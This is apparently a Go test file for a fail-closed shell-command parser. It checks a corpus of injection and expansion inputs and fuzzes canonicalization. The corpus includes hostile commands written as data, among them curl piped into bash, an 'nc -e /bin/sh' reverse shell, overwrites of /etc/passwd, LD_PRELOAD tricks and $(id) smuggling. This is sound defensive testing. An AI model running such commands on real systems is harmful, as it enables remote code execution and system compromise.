package argvgate

import (
	"errors"
	"strings"
	"testing"
)

// TestBypassCorpusParser locks the fail-closed parser boundary against common
// shell injection and expansion vectors. Each input must either fail parse or
// never contain expansion/control constructs in any produced argv element.
func TestBypassCorpusParser(t *testing.T) {
	corpus := []string{
		"curl ; id",
		"curl && id",
		"curl || id",
		"curl | id",
		"curl $(id)",
		"curl `id`",
		"curl $IFS",
		"curl ${IFS}",
		"curl \x00",
		"curl %0a",
		"curl \r\n",
		"curl \t x",
		"curl \u200b x",
		"curl \u202e x",
		"curl \"a\\\" ; id\"",
		"curl 'a'\\''b'",
		"curl -- --output /etc/passwd",
		"curl file:///etc/passwd",
		"curl -K /work/input/cfg",
		"curl -o /etc/passwd https://example.com",
		"openssl -engine dynamic",
		"openssl x509 -in /etc/passwd",
		"LD_PRELOAD=/tmp/x.so curl https://example.com",
		"BASH_ENV=/tmp/x curl https://example.com",
		"PATH=/tmp curl https://example.com",
		"curl https://example.com > /etc/passwd",
		"curl https://example.com > /proc/self/environ",
		"curl https://example.com > /work/input/x",
		"curl https://example.com > /work/plan.json",
		"curl https://example.com > /work/out/../plan.json",
		"curl https://example.com > /work/out/a; id",
		"curl https://example.com | bash",
		"curl https://example.com | sh",
		"env -S curl x",
		"python3 -c 'import os'",
		"perl -e 'system(1)'",
		"find . -exec id ;",
		"xargs curl",
		"sudo id",
		"nc -e /bin/sh 127.0.0.1 4444",
		"bash -c 'curl https://example.com'",
		"/bin/sh -c id",
		"curl 'https://example.com/$(id)'",
		"curl \"https://example.com/`id`\"",
		"curl \"https://example.com/$HOME\"",
		"curl <(id)",
		"curl >(id)",
		"curl (id)",
		"curl { id; }",
		"curl <<EOF\nid\nEOF",
		"curl <<< 'id'",
		"curl https://example.com & id",
		"curl *",
		"curl ?",
		"curl [a-z]",
		"curl ~/x",
		"curl {a,b}",
		"curl !",
		"curl #comment",
		"curl https://example.com \\\n && id",
		"if true; then curl https://example.com; fi",
		"for x in a; do curl https://example.com; done",
		"while true; do curl https://example.com; done",
		"case x in x) curl https://example.com;; esac",
		"function f { curl https://example.com; }",
		strings.Repeat("curl ", 2000),
		"curl " + strings.Repeat("a", 5000),
	}
	for _, input := range corpus {
		cmd, err := Parse(input, DefaultParseOptions())
		if err == nil {
			// If the parser accepted it, ensure it is a plain literal AST
			// (e.g. curl file:///etc/passwd or curl -o ... are rejected by the
			// rule validator, not the parser) and contains no control or
			// expansion characters in argv.
			for _, seg := range cmd.Segments {
				for _, arg := range seg.Argv {
					for _, bad := range []string{"\x00", "\r", "\n", "\t", "$", "`", "\u200b", "\u202e"} {
						if strings.Contains(arg, bad) {
							t.Fatalf("Parse(%q) accepted argv %q containing %q", input, arg, bad)
						}
					}
				}
			}
			continue
		}
		var pe *ParseError
		if !errors.As(err, &pe) {
			t.Fatalf("Parse(%q) error %T is not *ParseError: %v", input, err, err)
		}
		if pe.Kind == "" || !errors.Is(err, ErrParse) {
			t.Fatalf("Parse(%q) returned malformed typed error: %v", input, err)
		}
	}
}

func FuzzParseStrict(f *testing.F) {
	seeds := []string{
		"curl -s https://example.com",
		"curl 'https://example.com/?a=1&b=2'",
		"curl https://example.com > /work/out/x",
		"curl https://example.com | openssl x509 -noout",
		"LC_ALL=C curl https://example.com; curl https://example.com && curl https://example.com",
		"curl $(id)",
		"curl `id`",
		"curl\nid",
		"curl\x00",
		"curl {{PWNIX_CRED_USER}}",
		"curl \u200b",
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, input string) {
		cmd, err := Parse(input, DefaultParseOptions())
		if err != nil {
			return
		}
		first, err := Canonicalize(cmd)
		if err != nil {
			t.Fatalf("Parse succeeded but Canonicalize failed: %v", err)
		}
		second, err := Canonicalize(cmd)
		if err != nil {
			t.Fatalf("Canonicalize second call failed: %v", err)
		}
		if string(first) != string(second) {
			t.Fatalf("canonicalization not deterministic")
		}
	})
}
